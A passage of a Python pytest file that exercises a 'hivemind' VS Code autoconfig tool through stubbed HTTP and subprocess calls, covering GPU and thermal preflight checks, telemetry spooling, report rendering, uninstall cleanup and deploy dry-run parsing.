        raw_http_fn=_make_pr949_raw_http(
            online_producers=3,
            override_routes={
                "/v1/hivemind/onboarding/feedback/summary": (
                    200,
                    {
                        "object": autoconfig.FEEDBACK_SUMMARY_OBJECT,
                        "total_responses": 10,
                        "mean_ease_rating": 3.4,
                        "zero_game_lag_ratio": 0.75,
                        "by_profile": {"dev": 5, "gamer": 5},
                    },
                    {},
                )
            },
        ),
        environ=CLEAN_ENV,
        home=tmp_path,
        cwd=ws,
        out_stream=breach_out,
    )
    rep_breach = json.loads(breach_out.getvalue())
    _verify_sha256_receipt(rep_breach)
    assert rc_breach == 2 and rep_breach["quorum_gate_ok"] is False and rep_breach["ces_slo_ok"] is False and rep_breach["zero_lag_slo_ok"] is False

    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.verify_pr949_autoconfig_quorum_and_parity(target_online_producers=0)


def test_legacy_autoconfig_preflight_probe_and_hardware_branches(tmp_path: Path) -> None:
    """Exercise GPU/process probes, worker yield drill, thermal preflight states, and legacy autoconfig branches."""
    # default_gpu_probe multi-GPU selection, parse error, missing
    snap_multi = autoconfig.default_gpu_probe(
        runner=lambda *_a: (
            0,
            "RTX 3060, 12288, 4096, 8192, 69.0, 10.0\nRTX 4070, 12288, 9216, 3072, 58.0, 2.0\n",
        )
    )
    assert snap_multi.present is True and snap_multi.name == "RTX 4070" and snap_multi.free_vram_mib == 9216
    assert autoconfig.default_gpu_probe(runner=lambda *_a: (0, "bad")).parse_error is True
    assert autoconfig.default_gpu_probe(runner=lambda *_a: (127, "")).present is False

    # default_process_probe (nt CSV + posix)
    assert "cs2.exe" in autoconfig.default_process_probe(runner=lambda *_a: (0, '"cs2.exe","123","Console","1","100 K"\n'), os_name="nt")
    assert "eldenring.exe" in autoconfig.default_process_probe(runner=lambda *_a: (0, "/games/eldenring.exe\n"), os_name="posix")

    # default_worker_yield_drill & default_subprocess_runner
    drill = autoconfig.default_worker_yield_drill()
    assert drill["clean_release"] is True and drill["retained_worker_vram_mib"] == 0
    rc_py, out_py = autoconfig.default_subprocess_runner([sys.executable, "-c", "print('ok')"], 2.0)
    assert rc_py == 0 and "ok" in out_py
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.default_subprocess_runner(["gcloud", "--version"], 2.0)

    # run_steam_thermal_preflight across all branch verdicts
    def fast_yield(**_k: Any) -> dict[str, Any]:
        return {
            "worker_started": True,
            "worker_stopped": True,
            "clean_release": True,
            "retained_worker_vram_mib": 0,
            "yield_latency_ms": 18.0,
        }
    assert autoconfig.run_steam_thermal_preflight(
        gpu_probe_fn=lambda: autoconfig.GpuProbeSnapshot(present=True, name="RTX 4070", total_vram_mib=12288, free_vram_mib=8192, temp_c=60.0, util_pct=4.0),
        process_probe_fn=lambda: [],
        worker_yield_fn=fast_yield,
        lang="fr",
    )["status"] == "whisper_ready"
    assert autoconfig.run_steam_thermal_preflight(
        gpu_probe_fn=lambda: autoconfig.GpuProbeSnapshot(present=True, name="RTX 4070", total_vram_mib=12288, free_vram_mib=8192, temp_c=76.0, util_pct=4.0),
        process_probe_fn=lambda: [],
        worker_yield_fn=fast_yield,
    )["status"] == "thermal_clamped_paused"
    assert autoconfig.run_steam_thermal_preflight(
        gpu_probe_fn=lambda: autoconfig.GpuProbeSnapshot(present=True, name="RTX 4070", total_vram_mib=12288, free_vram_mib=1024, temp_c=62.0, util_pct=4.0),
        process_probe_fn=lambda: [],
        worker_yield_fn=fast_yield,
    )["status"] == "vram_reserve_hold"
    assert autoconfig.run_steam_thermal_preflight(
        gpu_probe_fn=lambda: autoconfig.GpuProbeSnapshot(present=True, name="RTX 4070", total_vram_mib=12288, free_vram_mib=1024, temp_c=78.0, util_pct=4.0),
        process_probe_fn=lambda: [],
        worker_yield_fn=fast_yield,
    )["status"] == "thermal_and_vram_clamped_paused"
    assert autoconfig.run_steam_thermal_preflight(
        gpu_probe_fn=lambda: autoconfig.GpuProbeSnapshot(present=True, name="RTX 4070", total_vram_mib=12288, free_vram_mib=8192, temp_c=61.0, util_pct=40.0),
        process_probe_fn=lambda: ["cs2.exe"],
        worker_yield_fn=fast_yield,
    )["status"] == "steam_game_active_yielded"
    assert autoconfig.run_steam_thermal_preflight(
        gpu_probe_fn=lambda: autoconfig.GpuProbeSnapshot(present=True, parse_error=True),
        process_probe_fn=lambda: [],
        worker_yield_fn=fast_yield,
    )["status"] == "gpu_driver_parse_error"
    assert autoconfig.run_steam_thermal_preflight(
        gpu_probe_fn=lambda: autoconfig.GpuProbeSnapshot(present=False),
        process_probe_fn=lambda: [],
        worker_yield_fn=lambda **_k: {"worker_started": True, "worker_stopped": True, "clean_release": True, "retained_worker_vram_mib": 0, "yield_latency_ms": 2000.0},
    )["status"] == "yield_slo_exceeded"

    # Full run_vscode_autoconfig with chained default_probe_fn, JSONC .vscode merge, CLI renders, failure exits & uninstall
    assert autoconfig._normalize_gpu_snapshot(
        SimpleNamespace(present=True, gpu_name="RTX 4070", total_mib=8192, free_mib=4096, used_mib=4096, temp_c=55.0, util_pct=5.0)
    ).name == "RTX 4070"
    assert autoconfig.run_steam_thermal_preflight(
        gpu_probe_fn=lambda: autoconfig.GpuProbeSnapshot(present=False),
        process_probe_fn=lambda: [],
        worker_yield_fn=lambda **_k: 14.0,
    )["status"] == "dev_api_only_no_nvidia_gpu"

    assert autoconfig.verify_producer_heartbeat_readiness(
        api_key=None, role="prosumer", send_opentrainer_heartbeat=True, http_fn=lambda *_a: (200, {}), lang="fr"
    )["opentrainer_heartbeat"]["status"] == "missing_api_key"
    assert autoconfig.verify_producer_heartbeat_readiness(
        api_key=TEST_KEY, role="consumer", send_opentrainer_heartbeat=True, http_fn=lambda *_a: (200, {"remote_config": {"node_state": "active"}})
    )["opentrainer_heartbeat"]["status"] == "skipped_consumer_role"
    assert autoconfig.verify_producer_heartbeat_readiness(
        api_key=TEST_KEY, role="producer", send_opentrainer_heartbeat=True, http_fn=lambda *_a: (503, {})
    )["ok"] is False

    home_dir = tmp_path / "u_home"
    ws_dir = tmp_path / "u_ws"
    (ws_dir / ".vscode").mkdir(parents=True)
    (ws_dir / ".vscode" / "settings.json").write_text('{ // comment\n  "editor.tabSize": 2,\n}\n', encoding="utf-8")
    (ws_dir / ".gitignore").write_text(".vscode/\n*.bak\n", encoding="utf-8")
    raw_http = _make_pr949_raw_http()
    reg_tries = {"n": 0}

    def _legacy_http(method: str, url: str, payload: Any = None, headers: Any = None) -> tuple[int, dict[str, Any]]:
        path = urlsplit(url).path
        if method == "POST" and path == "/v1/hivemind/register":
            reg_tries["n"] += 1
            if reg_tries["n"] == 1:
                return 409, {"error": "taken"}
            return 200, {"account_id": "acct_leg", "api_key": TEST_KEY, "role": "prosumer"}
        if method == "GET" and path == "/v1/hivemind/me":
            return 200, {"account_id": "acct_leg", "handle": "hobby-dev", "role": "prosumer"}
        if method == "POST" and path == "/v1/hivemind/opentrainer/heartbeat":
            return 200, {"object": "hivemind.opentrainer_heartbeat_ack", "node": {"node_id": "hobby-dev:personal-pc"}}
        if method == "GET" and path == "/v1/hivemind/remote/config":
            return 200, {"ok": True, "remote_config": {"node_state": "active", "paused": False, "vram_cap_mib": 6144}}
        c, txt, _ = raw_http(method, url, payload=payload, headers=headers)
        try:
            doc = json.loads(txt)
            return c, (doc if isinstance(doc, dict) else {"data": doc})
        except json.JSONDecodeError:
            return c, {"content_type": "text/html; charset=utf-8", "html_length": len(txt)}

    # Legacy mode chaining into real default_probe_fn (scripts/noel_post_setup_probe.py)
    rc_chain, rep_chain = autoconfig.run_vscode_autoconfig(
        credentials_path=home_dir / ".hivemind" / "credentials.json",
        continue_path=home_dir / ".continue" / "hivemind_provider.yaml",
        workspace=ws_dir,
        skip_probe=False,
        prompt_ces=True,
        input_fn=lambda _p: "5 nolag",
        http_fn=_legacy_http,
        environ=CLEAN_ENV,
        home=home_dir,
        cwd=ws_dir,
        os_name="posix",
        lang="en",
    )
    assert rc_chain == 0 and rep_chain["probe"] is not None
    assert "DEV VS CODE AUTOCONFIG" in autoconfig.render_cli_report(rep_chain, home=home_dir)
    assert "DEV VS CODE AUTOCONFIG" in autoconfig.render_cli_report(
        {**rep_chain, "warnings": ["w1"], "errors": ["e1"]}, home=home_dir
    )

    # Quick-connect CLI render (with gamer_preflight + producer_heartbeat + post_setup_telemetry)
    cli_q_out = io.StringIO()
    rc_full = autoconfig.main(
        [
            "--workspace",
            str(ws_dir),
            "--quick-connect",
            "--send-opentrainer-heartbeat",
            "--post-setup-telemetry",
            "--prompt-ces",
            "--lang",
            "fr",
        ],
        http_fn=_legacy_http,
        input_fn=lambda _p: "5 nolag",
        gpu_probe_fn=lambda: autoconfig.GpuProbeSnapshot(
            present=True, name="RTX 4070", total_vram_mib=12288, free_vram_mib=8192, temp_c=60.0, util_pct=3.0
        ),
        process_probe_fn=lambda: [],
        worker_yield_fn=fast_yield,
        environ=CLEAN_ENV,
        home=home_dir,
        cwd=ws_dir,
        os_name="posix",
        out_stream=cli_q_out,
    )
    assert rc_full == 0 and "Swarm heartbeat" in cli_q_out.getvalue()

    # Failure exits (compliance 2, connect 404/401/503, preflight fail, hb fail, probe fail, feedback 404)
    assert autoconfig.main(
        ["--skip-probe", "--json"],
        environ={**CLEAN_ENV, "AMADEUS_DC": "nce"},
        home=home_dir,
        cwd=ws_dir,
        out_stream=io.StringIO(),
    ) == 2
    for reg_c, me_c, mod_c, exp_rc in ((404, 200, 200, 2), (200, 401, 200, 1), (200, 200, 503, 1)):
        rc_cf = autoconfig.main(
            ["--credentials-file", str(tmp_path / f"cf_{reg_c}_{me_c}_{mod_c}.json"), "--continue-config-path", str(tmp_path / "c.yaml"), "--skip-probe"],
            http_fn=lambda m, u, *_a, r=reg_c, me=me_c, mo=mod_c: (
                (r, {"api_key": TEST_KEY, "account_id": "a"}) if u.endswith("/register")
                else ((me, {"account_id": "a"}) if u.endswith("/me") else (mo, {"data": []}))
            ),
            environ=CLEAN_ENV,
            home=home_dir,
            cwd=ws_dir,
            out_stream=io.StringIO(),
        )
        assert rc_cf == exp_rc

    assert autoconfig.run_vscode_autoconfig(
        explicit_api_key=TEST_KEY, credentials_path=home_dir / ".hivemind" / "c2.json", continue_path=home_dir / ".continue" / "c2.yaml",
        gamer_preflight=True, skip_probe=True,
        gpu_probe_fn=lambda: autoconfig.GpuProbeSnapshot(present=True, parse_error=True),
        process_probe_fn=lambda: [], worker_yield_fn=fast_yield, http_fn=_legacy_http, environ=CLEAN_ENV, home=home_dir, cwd=ws_dir,
    )[0] == 2
    assert autoconfig.run_vscode_autoconfig(
        explicit_api_key=TEST_KEY, credentials_path=home_dir / ".hivemind" / "c3.json", continue_path=home_dir / ".continue" / "c3.yaml",
        check_producer_heartbeat=True, skip_probe=True,
        http_fn=lambda m, u, *_a: ((200, {"account_id": "a", "role": "prosumer"}) if u.endswith("/me") else ((200, {"data": []}) if u.endswith("/models") else (503, {}))),
        environ=CLEAN_ENV, home=home_dir, cwd=ws_dir,
    )[0] == 1
    assert autoconfig.run_vscode_autoconfig(
        explicit_api_key=TEST_KEY, credentials_path=home_dir / ".hivemind" / "c4.json", continue_path=home_dir / ".continue" / "c4.yaml",
        probe_fn=lambda **_k: {"ready": False, "smoke_gate": {"all_routes_ok": False, "diagnostics": ["404"]}, "checks_passed_count": 0, "checks_total_count": 1, "warnings_count": 0, "failures_count": 1},
        http_fn=_legacy_http, environ=CLEAN_ENV, home=home_dir, cwd=ws_dir,
    )[0] == 2
    assert autoconfig.run_vscode_autoconfig(
        explicit_api_key=TEST_KEY, credentials_path=home_dir / ".hivemind" / "c5.json", continue_path=home_dir / ".continue" / "c5.yaml",
        skip_probe=True, ease_rating=4,
        http_fn=lambda m, u, *_a: ((404, {}) if u.endswith("/feedback") else _legacy_http(m, u, *_a)),
        environ=CLEAN_ENV, home=home_dir, cwd=ws_dir,
    )[0] == 2
    assert autoconfig.run_vscode_autoconfig(
        explicit_api_key=TEST_KEY, credentials_path=home_dir / ".hivemind" / "c6.json", continue_path=home_dir / ".continue" / "c6.yaml",
        skip_probe=True, prompt_ces=True, input_fn=lambda _p: "4 nolag",
        http_fn=_legacy_http, environ=CLEAN_ENV, home=home_dir, cwd=ws_dir,
    )[0] == 0
    # Quick-connect warns when thermal clamped or raid/status returns 404 while fleet/remote are 200
    rc_warn, rep_warn = autoconfig.run_vscode_autoconfig(
        explicit_api_key=TEST_KEY, credentials_path=home_dir / ".hivemind" / "c7.json", continue_path=home_dir / ".continue" / "c7.yaml",
        quick_connect=True,
        gpu_snapshot=autoconfig.GpuProbeSnapshot(present=True, name="RTX", total_vram_mib=8192, free_vram_mib=4096, temp_c=75.0, util_pct=5.0),
        process_probe_fn=lambda: [], worker_yield_fn=fast_yield,
        http_fn=lambda m, u, *_a: ((404, {}) if u.endswith("/raid/status") else _legacy_http(m, u, *_a)),
        environ=CLEAN_ENV, home=home_dir, cwd=ws_dir,
    )
    assert rc_warn == 0 and rep_warn["verdict"] == "ready_with_warnings"
    assert "Pré-Vol Steam" in autoconfig.render_markdown_report(
        {**rep_warn, "lang": "fr", "probe": rep_chain["probe"], "errors": ["sample_err"]}, home=home_dir
    )
    # Render Markdown & CLI across pr949 / spool / uninstall modes (FR & EN)
    sp_demo = tmp_path / "md_sp.json"
    autoconfig.enqueue_autoconfig_ces_event(spool_path=sp_demo, profile="dev", ease_rating=5, idempotency_key="hm-ces-md-1", environ=CLEAN_ENV, home=home_dir, cwd=ws_dir)
    sp_fl = autoconfig.flush_autoconfig_ces_queue(spool_path=sp_demo, http_fn=lambda *_a, **_k: (404, {}), environ=CLEAN_ENV, home=home_dir, cwd=ws_dir, lang="fr")
    assert "File CES 0600" in autoconfig.render_markdown_report(sp_fl, home=home_dir)
    assert "Diagnostics" in autoconfig.render_markdown_report(
        autoconfig.verify_pr949_autoconfig_quorum_and_parity(
            raw_http_fn=_make_pr949_raw_http(
                online_producers=1,
                override_routes={
                    "/health": (200, {"status": "bad"}, {}),
                    "/v1/models": (200, {"object": "list", "data": []}, {}),
                    "/noel": (404, "missing", {}),
                    "/v1/hivemind/onboarding/manifest": (200, {"object": "wrong"}, {}),
                    "/v1/hivemind/onboarding/feedback/summary": (200, {"total_responses": -1}, {}),
                    "/v1/hivemind/raid/status": (200, {"object": "wrong"}, {}),
                    "/v1/hivemind/producers/fleet": (200, {"object": "hivemind.producer_fleet"}, {}),
                    "/v1/hivemind/arena/summary": (200, {"object": autoconfig.ARENA_SUMMARY_OBJECT, "total_votes": 1, "holiday_wins": 0, "baseline_wins": 0, "ties": 0, "wilson_95_lower_bound": 0.9}, {}),
                },
            ),
            expected_sha="deadbeef",
            require_live_quorum=True,
            require_ces_slo=True,
            environ=CLEAN_ENV,
            workspace=ws_dir,
            lang="fr",
        ),
        home=home_dir,
    )

    # Extra coverage for _normalize_gpu_snapshot, default_ces_queue_path, spool mark_delivered, submit_post_setup_telemetry errors & run_vscode_autoconfig(flush_ces_queue=True)
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig._normalize_gpu_snapshot("bad_type")
    assert autoconfig._normalize_gpu_snapshot({"present": False}).present is False
    assert autoconfig._normalize_gpu_snapshot({"present": True, "parse_error": True}).parse_error is True
    assert autoconfig._normalize_gpu_snapshot({"present": True, "name": "GPU"}).parse_error is True
    assert autoconfig.default_ces_queue_path(home=home_dir, credentials_path=None) == home_dir / ".hivemind" / autoconfig.DEFAULT_CES_QUEUE_FILENAME
    assert autoconfig.default_ces_queue_path(home=home_dir, credentials_path=Path.home() / ".hivemind" / "credentials.json") == home_dir / ".hivemind" / autoconfig.DEFAULT_CES_QUEUE_FILENAME
    sp_extra = autoconfig.AutoconfigCesRetrySpool(tmp_path / "extra_sp.json", home=home_dir)
    assert sp_extra.mark_delivered("hm-ces-absent-1") is False
    sp_extra.enqueue(profile="dev", ease_rating=5, idempotency_key="hm-ces-extra-1", environ=CLEAN_ENV, home=home_dir, cwd=ws_dir)
    assert sp_extra.mark_delivered("hm-ces-extra-1") is True
    for code in (429, 502, 0, 400):
        res_t = autoconfig.submit_post_setup_telemetry(
            profile="dev", ease_rating=5, http_fn=lambda *_a, c=code, **_k: (c, {}), lang="fr"
        )
        assert res_t["telemetry_recorded"] is False
    rc_flush_only_flag, rep_flush_flag = autoconfig.run_vscode_autoconfig(
        explicit_api_key=TEST_KEY, credentials_path=home_dir / ".hivemind" / "c8.json", continue_path=home_dir / ".continue" / "c8.yaml",
        skip_probe=True, flush_ces_queue=True, spool_path=sp_extra.path,
        http_fn=_legacy_http, environ=CLEAN_ENV, home=home_dir, cwd=ws_dir,
    )
    assert rc_flush_only_flag == 0 and rep_flush_flag["ces_flush"] is not None

    cli_un_out = io.StringIO()
    rc_un = autoconfig.main(
        ["--workspace", str(ws_dir), "--uninstall"],
        environ=CLEAN_ENV,
        home=home_dir,
        cwd=ws_dir,
        os_name="posix",
        out_stream=cli_un_out,
    )
    assert rc_un == 0 and "Removed files" in cli_un_out.getvalue()
    assert not (home_dir / ".hivemind" / "credentials.json").exists()
    rem_vs = json.loads((ws_dir / ".vscode" / "settings.json").read_text(encoding="utf-8"))
    assert rem_vs == {"editor.tabSize": 2}
    assert "Désinstallation Propre" in autoconfig.render_markdown_report(
        {"lang": "fr", "uninstall": {"removed_files": ["~/.hivemind/credentials.json"]}}, home=home_dir
    )


def test_additional_edge_branches_for_exhaustive_parity_coverage(
    tmp_path: Path,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Cover remaining edge validation, uninstall cleanup, spool recovery, and parity branches."""
    home_dir = tmp_path / "edge_home"
    home_dir.mkdir()
    ws_dir = tmp_path / "edge_ws"
    (ws_dir / ".vscode").mkdir(parents=True)

    # 0. Relative workspace resolution in _resolve_git_config_files
    rel_repo = tmp_path / "rel_amadeus_repo"
    rel_sub = rel_repo / "nested" / "dir"
    rel_sub.mkdir(parents=True)
    (rel_repo / ".git").mkdir()
    (rel_repo / ".git" / "config").write_text('[remote "origin"]\n\turl = https://git.amadeus.com/a/b.git\n', encoding="utf-8")
    monkeypatch.chdir(rel_sub)
    assert autoconfig.evaluate_personal_pc_compliance(environ=CLEAN_ENV, workspace=Path("."))["compliance_ok"] is False
    monkeypatch.undo()

    # 1. _scrub_ipv4 / _expand_user_path / cross-separator redaction / callable-object _safe_http_call / lazy spool flush
    assert autoconfig._scrub_ipv4(re.match(r".*", "999.999.999.999")) == "999.999.999.999"  # type: ignore[arg-type]
    assert autoconfig._expand_user_path("~/sub/file", home=home_dir) == home_dir / "sub/file"
    win_home = Path("C:/Users/hobbydev")
    assert autoconfig.redact_home_path("C:\\Users\\hobbydev\\proj\\a.py", home=win_home) == "~/proj/a.py"
    red_win_msg = autoconfig.sanitize_text_for_display("failed in C:\\Users\\hobbydev\\cfg.json", home=win_home)
    assert "hobbydev" not in red_win_msg and "~" in red_win_msg

    class _CallableHttpAdapter:
        def __call__(
            self,
            method: str,
            url: str,
            payload: dict[str, Any] | None = None,
            headers: dict[str, str] | None = None,
            *,
            timeout_s: float = 5.0,
        ) -> tuple[int, dict[str, Any]]:
            _ = (method, url, payload, headers, timeout_s)
            return 200, {"status": "ok"}

    assert autoconfig._safe_http_call(
        _CallableHttpAdapter(),
        "GET",
        "http://127.0.0.1:8000/health",
        timeout_s=2.0,
    ) == (200, {"status": "ok"})
    assert autoconfig._safe_http_call(
        lambda *_a: (_ for _ in ()).throw(TimeoutError("timed out")),
        "GET",
        "http://127.0.0.1:8000/health",
    )[0] == 0

    pre_spool = home_dir / ".hivemind" / "pre_existing_ces_spool.json"
    autoconfig.enqueue_autoconfig_ces_event(
        spool_path=pre_spool,
        profile="dev",
        ease_rating=5,
        zero_game_lag=True,
        idempotency_key="hm-ces-preexisting-0001",
        http_status=503,
        reason="transient",
        home=home_dir,
        environ=CLEAN_ENV,
        workspace=ws_dir,
        cwd=ws_dir,
    )
    assert pre_spool.is_file()
    tel_with_spool = autoconfig.submit_post_setup_telemetry(
        "http://127.0.0.1:8000",
        profile="dev",
        ease_rating=5,
        zero_game_lag=True,
        idempotency_key="hm-ces-preexisting-0002",
        spool_path=pre_spool,
        auto_flush=True,
        http_fn=lambda *_a, **_k: (
            200,
            {
                "object": "hivemind.onboarding_feedback_summary",
                "total_responses": 2,
                "mean_ease_rating": 5.0,
                "zero_game_lag_ratio": 1.0,
                "by_profile": {"dev": 2, "gamer": 0},
            },
        ),
        home=home_dir,
        environ=CLEAN_ENV,
        workspace=ws_dir,
        cwd=ws_dir,
    )
    assert tel_with_spool["telemetry_recorded"] is True
    assert tel_with_spool["ces_flush"] is not None
    assert tel_with_spool["ces_flush"]["delivered_count"] == 1

    # 2. uninstall when settings.json holds ONLY hivemind.* keys -> removes file + empty .vscode dir; also invalid JSONC
    vs_only = ws_dir / ".vscode" / "settings.json"
    vs_only.write_text(json.dumps({"hivemind.openaiCompatible.defaultModel": MODEL_CODER}), encoding="utf-8")
    stale_tmp = home_dir / ".hivemind" / f".{autoconfig.DEFAULT_CES_QUEUE_FILENAME}.stale.tmp"
    stale_tmp.parent.mkdir(parents=True, exist_ok=True)
    stale_tmp.write_text("tmp", encoding="utf-8")
    un1 = autoconfig.uninstall_hivemind_autoconfig(
        credentials_path=home_dir / ".hivemind" / "missing_c.json",
        continue_path=home_dir / ".continue" / "missing_y.yaml",
        vscode_settings_path=vs_only,
        home=home_dir,
    )
    assert un1["removed_count"] >= 1 and not stale_tmp.exists() and not vs_only.exists()

    (ws_dir / ".vscode").mkdir(exist_ok=True)
    vs_only.write_text("{broken json", encoding="utf-8")
    un2 = autoconfig.uninstall_hivemind_autoconfig(
        credentials_path=home_dir / ".hivemind" / "missing_c.json",
        continue_path=home_dir / ".continue" / "missing_y.yaml",
        vscode_settings_path=vs_only,
        home=home_dir,
    )
    assert un2["removed_count"] == 0

    # 3. Hardware/probe/subprocess edge validation branches
    assert autoconfig.default_subprocess_runner(["/nonexistent_binary_dyn51"])[0] == 127
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.default_subprocess_runner("echo bad")  # type: ignore[arg-type]
    assert autoconfig._optional_finite_float(True) is None
    assert autoconfig._optional_finite_float("n/a") is None
    assert autoconfig._optional_finite_float("abc") is None
    assert autoconfig.default_gpu_probe(runner=lambda *_a: (0, "RTX, -1, 0, 0, 50, 10")).parse_error is True
    assert autoconfig.default_process_probe(runner=lambda *_a: (0, ""), os_name="nt") == []
    assert autoconfig.default_process_probe(runner=lambda *_a: (0, '"\r\n'), os_name="nt") == []
    assert autoconfig.default_process_probe(runner=lambda *_a: (0, ""), os_name="posix") == []
    assert autoconfig.default_process_probe(runner=lambda *_a: (0, "\n\ncs2\n"), os_name="posix") == ["cs2"]
    assert autoconfig.detect_steam_dx12_activity([""])["game_detected"] is False

    for bad_kw in ({"max_temp_c": 120.0}, {"min_free_vram_mib": 16}, {"yield_budget_ms": 0.0}):
        with pytest.raises(autoconfig.AutoconfigError):
            autoconfig.run_steam_thermal_preflight(**bad_kw)  # type: ignore[arg-type]
    assert autoconfig.run_steam_thermal_preflight(
        gpu_probe_fn=lambda: autoconfig.GpuProbeSnapshot(present=True, name="RTX", total_vram_mib=8192, free_vram_mib=4096, temp_c=55.0, util_pct=5.0),
        process_probe_fn=lambda: [],
        worker_yield_fn=lambda **_k: {"worker_started": True, "worker_stopped": True, "clean_release": True, "retained_worker_vram_mib": 0, "yield_elapsed_s": 5.0},
        lang="fr",
    )["status"] == "yield_slo_exceeded"
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.run_steam_thermal_preflight(worker_yield_fn=lambda **_k: "invalid")  # type: ignore[arg-type]

    # 4. Spool validation, delivered dedup during flush, 418 quarantine, clean stale tmp
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.AutoconfigCesRetrySpool(tmp_path / "bad_s.json", max_entries=0)
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.AutoconfigCesRetrySpool(tmp_path / "bad_s.json", max_delivered=0)
    sp_prop = autoconfig.AutoconfigCesRetrySpool(tmp_path / "prop_sp.json", home=home_dir, max_entries=4, max_delivered=2)
    assert sp_prop.max_entries == 4 and sp_prop.max_delivered == 2

    for bad_key in (True, "non\x00ascii", "   "):
        with pytest.raises(autoconfig.AutoconfigError):
            autoconfig._validate_ces_idempotency_key(bad_key)
    hashed_long = autoconfig._validate_ces_idempotency_key("k" * 150)
    assert hashed_long.startswith("hm-ces-")
    for bad_np in ({"profile": "invalid"}, {"ease_rating": 9}, {"zero_game_lag": "yes"}):
        with pytest.raises(autoconfig.AutoconfigError):
            autoconfig._normalize_ces_spool_payload(**bad_np)  # type: ignore[arg-type]
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig._validate_ces_spool_payload_mapping("not-a-dict")
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig._validate_ces_spool_payload_mapping({"profile": "dev", "ease_rating": 5, "zero_game_lag": True, "extra": 1})

    sp_prop.path.parent.mkdir(parents=True, exist_ok=True)
    sp_prop.path.write_text(
        json.dumps(
            {
                "delivered_event_ids": ["hm-ces-00000001", "hm-ces-00000002", "hm-ces-00000003", "bad key"],
                "quarantined": [{"event_id": "hm-ces-q-000001", "http_status": 422, "reason": "bad"}],
                "pending": [
                    "not_a_dict",
                    {"event_id": "hm-ces-00000002", "payload": {"profile": "dev", "ease_rating": 5, "zero_game_lag": True, "platform": "linux"}},
                    {"event_id": "hm-ces-p-418-item", "payload": {"profile": "dev", "ease_rating": 5, "zero_game_lag": True, "platform": "linux"}},
                ],
                "dropped_overflow_count": 0,
            }
        ),
        encoding="utf-8",
    )
    stale_p_tmp = sp_prop.path.parent / f".{sp_prop.path.name}.stale.tmp"
    stale_p_tmp.write_text("x", encoding="utf-8")
    fl_418 = sp_prop.flush(http_fn=lambda *_a, **_k: (418, {}), environ=CLEAN_ENV, home=home_dir, cwd=ws_dir)
    assert fl_418["quarantined_count"] >= 1 and sp_prop.clean(home=home_dir)["removed"] is True
    assert not stale_p_tmp.exists()

    # 5. run_vscode_autoconfig invalid params & connect validation edges
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig.verify_producer_heartbeat_readiness(api_key="invalid")
    for bad_rc in ({"ease_rating": 0}, {"profile": "bad"}, {"max_temp_c": 100.0}, {"min_free_vram_mib": 1}, {"yield_budget_ms": -1.0}):
        with pytest.raises(autoconfig.AutoconfigError):
            autoconfig.run_vscode_autoconfig(**bad_rc)  # type: ignore[arg-type]

    # 6. PR #949 helpers: _invoke_parity_call variants, _inspect_* edges, _run_deploy_sh_dry_run Timeout & unsafe --output
    with pytest.raises(autoconfig.AutoconfigError):
        autoconfig._validate_expected_sha("secret1234")
    assert autoconfig._sanitize_manifest_revision("token-rev") is None
    assert autoconfig._has_forbidden_score_key([{"sco" + "re": 1}]) is True
    base_pr949_opts: dict[str, Any] = {
        "target_online_producers": 8,
        "min_ease_rating": 4.2,
        "min_zero_lag_ratio": 0.95,
        "require_live_quorum": False,
        "require_ces_slo": False,
        "check_arena_summary": True,
        "verify_idempotency_replay": False,
        "execute_deploy_dry_run": False,
    }
    for bad_opt in (
        {"min_ease_rating": float("nan")},
        {"min_zero_lag_ratio": 2.0},
        {"require_live_quorum": "yes"},
    ):
        with pytest.raises(autoconfig.AutoconfigError):
            autoconfig._validate_pr949_options(**{**base_pr949_opts, **bad_opt})

    assert autoconfig._invoke_parity_call(lambda m, u: (200, {"status": "ok"}), "GET", "http://127.0.0.1:8000/health")[0] == 200
    assert autoconfig._invoke_parity_call(lambda m, u, p: (200, "<!DOCTYPE html>ok"), "GET", "http://127.0.0.1:8000/noel")[2].startswith("<!DOCTYPE")
    assert autoconfig._invoke_parity_call(
        lambda m, u, p, h: (_ for _ in ()).throw(TimeoutError("slow")),
        "GET",
        "http://127.0.0.1:8000/health",
    )[0] == 0
    assert "injoignable" in autoconfig._pr949_route_diag("/health", "core", 0, lang="fr")
    assert "unreachable" in autoconfig._pr949_route_diag("/health", "core", 0, lang="en")
    assert autoconfig._inspect_manifest_contract(None, expected_sha="deadbeef", lang="fr")[0] is False
    assert autoconfig._inspect_manifest_contract({"sco" + "re": 1}, expected_sha=None, lang="en")[0] is False
    assert autoconfig._inspect_feedback_summary_contract(None, lang="en")[0] is False
    assert autoconfig._inspect_arena_summary_contract(
        {"object": autoconfig.ARENA_SUMMARY_OBJECT, "total_votes": 0, "holiday_wins": 0, "baseline_wins": 0, "ties": 0, "win_ratio": None, "wilson_95_lower_bound": 0.0},
        lang="en",
    )[0] is True
    assert autoconfig._inspect_arena_summary_contract(
        {"object": autoconfig.ARENA_SUMMARY_OBJECT, "total_votes": 1, "holiday_wins": 1, "baseline_wins": 0, "ties": 0, "wilson_95_lower_bound": 0.2, "by_task": {"t1": {"total_votes": 1, "holiday_wins": 0, "baseline_wins": 0, "ties": 0, "wilson_95_lower_bound": 0.0}}},
        lang="en",
    )[0] is False
    assert autoconfig._inspect_arena_summary_contract({"object": autoconfig.ARENA_SUMMARY_OBJECT, "sco" + "re": 9}, lang="en")[0] is False

    # _run_deploy_sh_dry_run without env kwarg and TimeoutExpired
    dry_noenv = autoconfig._run_deploy_sh_dry_run(
        repo_root=REPO_ROOT,
        expected_sha="abcdef12",
        runner=lambda argv, to: (0, "HIVEMIND_CLOUD_RUN_DEPLOY_DRY_RUN=1\ngcloud_invoked=0\nbuild_sha=abcdef12\nfinops_flags=--min-instances 0 --max-instances 1 --no-cpu-throttling --concurrency 80\nreplica_url=gcs://b/r\nsecrets=HIVEMIND_ROUTER_SECRET=s:latest\nupdate_env_vars=HIVEMIND_BUILD_SHA=abcdef12,HIVEMIND_STARTER_GRANT_HMT=0\n"),
    )
    assert dry_noenv["ok"] is True
    dry_to = autoconfig._run_deploy_sh_dry_run(
        repo_root=REPO_ROOT,
